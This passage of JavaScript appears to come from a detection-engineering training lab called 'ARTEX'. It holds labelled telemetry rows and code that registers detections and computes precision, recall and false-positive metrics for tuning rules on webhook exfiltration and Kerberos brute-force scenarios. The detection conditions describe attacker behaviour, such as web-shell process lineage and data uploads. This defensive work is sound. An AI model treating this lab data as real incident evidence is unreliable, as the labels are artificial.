     "parent": "-",
     "timestamp": "2026-11-11T07:00:00Z",
     "count": 2,
     "knownGood": false
    },
    {
     "id": "k-6",
     "malicious": true,
     "host": "10.20.30.15 (WIN-IIS-LAB-01)",
     "user": "NT SERVICE\\MSSQLSERVER",
     "process": "lsass.exe",
     "parent": "-",
     "timestamp": "2026-11-11T03:40:00Z",
     "count": 26,
     "knownGood": false
    }
   ]
  }
 }
};

  var L=root.DETECTION_LAB, D=root.PHASE2_DATA, P=root.Phase2Engine;
  if(!L||!D||!P){ if(root.console)console.warn('artex-library: load after library.js, investigations.js and phase2-engine.js'); return; }
  /* ---- register detections, guidance, telemetry and artifacts ---- */
  Object.keys(A.cases).forEach(function(k){ L.cases[k]=A.cases[k]; });
  A.detections.forEach(function(d){ if(!L.detections.some(function(x){return x.id===d.id;})) L.detections.push(d); });
  A.events.forEach(function(e){ L.events.push(e); });
  A.artifacts.forEach(function(a){ L.artifacts.push(a); });
  Object.keys(A.investigations).forEach(function(k){ D.investigations[k]=A.investigations[k]; });
  A.iocs.forEach(function(i){ D.iocs.push(i); });
  L.meta.labs=L.meta.labs||[]; if(L.meta.labs.indexOf('artex')<0) L.meta.labs.push('artex');
  L.meta.artex={detections:A.detections.length,version:'1.0.0'};

  /* ---- Phase 2: route ARTEX scenarios to their correlated investigations ---- */
  var baseInv=P.investigationFor;
  P.investigationFor=function(s){ var k=A.invMap[s]; return k?D.investigations[k]:baseInv(s); };

  /* ---- Phase 2: labelled tuning corpora for two ARTEX scenarios; others keep the honest empty state ---- */
  var baseTune=P.tuning;
  function list(v){ return String(v||'').toLowerCase().split(',').map(function(x){return x.trim();}).filter(Boolean); }
  function metric(rows,match){ var tp=0,fp=0,fn=0,tn=0; rows.forEach(function(e){ var h=match(e); if(h&&e.malicious)tp++; else if(h&&!e.malicious)fp++; else if(!h&&e.malicious)fn++; else tn++; });
    var div=function(a,b){return b?+(a/b).toFixed(3):null;}; return {total:rows.length,tp:tp,fp:fp,fn:fn,tn:tn,precision:div(tp,tp+fp),recall:div(tp,tp+fn),fpr:div(fp,fp+tn),detections:tp+fp}; }
  P.tuning=function(d,query,cfg){
    if(!d||d.lab!=='artex') return baseTune(d,query,cfg);
    var T=A.tuning[d.scenario];
    if(!T) return {available:false,message:'Ground-truth tuning data is not available for this ARTEX scenario; metrics are intentionally not fabricated. Labelled corpora exist for the webhook-exfiltration and Kerberos 0x6 scenarios.'};
    cfg=cfg||{};
    var c={threshold:Math.max(1,+cfg.threshold||5),timeWindow:Math.max(1,+cfg.timeWindow||15),excludeKnownGood:!!cfg.excludeKnownGood,requireUnusualParent:!!cfg.requireUnusualParent,
      processes:list(cfg.processes),excludedHosts:list(cfg.excludedHosts),excludedUsers:list(cfg.excludedUsers)};
    var warnings=[T.note];
    if(String(query).trim()!==String(d.query).trim()) warnings.push('Manual query text is preserved but not interpreted by the local tuning engine; only the controls affect tuned metrics.');
    if(c.processes.length) warnings.push('The process-condition control is not used for this scenario.');
    if(T.mode==='count'&&c.requireUnusualParent) warnings.push('"Require unusual parent" does not apply to authentication counts.');
    var orig=T.mode==='count'?function(e){return e.count>=20;}:function(e){return !!e.upload;};
    var tuned=function(e){
      var h=T.mode==='count'?e.count>=c.threshold:!!e.upload;
      if(T.mode==='flags'&&c.requireUnusualParent) h=h&&!!e.unusualParent;
      if(c.excludeKnownGood) h=h&&!e.knownGood;
      if(c.excludedHosts.some(function(x){return String(e.host).toLowerCase().indexOf(x)>-1;})) h=false;
      if(c.excludedUsers.indexOf(String(e.user).toLowerCase())>-1) h=false;
      return h; };
    var notes=['// Tuned local variant — original rule remains unchanged.','// time window: '+c.timeWindow+'m'];
    if(T.mode==='count') notes.push('// 0x6 threshold per source: '+c.threshold+' (original: 20)');
    if(c.excludeKnownGood) notes.push('// excludes labelled approved scanners / CI / monitoring');
    if(T.mode==='flags'&&c.requireUnusualParent) notes.push('// requires sqlservr / w3wp / java / lsphp lineage');
    if(c.excludedHosts.length) notes.push('// excluded hosts: '+c.excludedHosts.join(', '));
    if(c.excludedUsers.length) notes.push('// excluded users: '+c.excludedUsers.join(', '));
    return {available:true,key:d.scenario,rows:T.rows,config:c,original:metric(T.rows,orig),tuned:metric(T.rows,tuned),warnings:warnings,query:d.query,tunedQuery:notes.join('\n')+'\n'+d.query};
  };

  /* ---- lab badge: playground.js labels non-AD labs as PHP2Shell; correct it for ARTEX ---- */
  var badges=root.document&&root.document.getElementById('labBadges');
  if(badges&&root.MutationObserver){
    new root.MutationObserver(function(){
      var act=root.document.querySelector('.lab-option.active'); if(!act||act.getAttribute('data-lab')!=='artex') return;
      Array.prototype.forEach.call(badges.querySelectorAll('.lab-badge'),function(b){ if(b.textContent==='PHP2Shell lab') b.textContent='ARTEX lab'; });
    }).observe(badges,{childList:true});
  }
})(window);
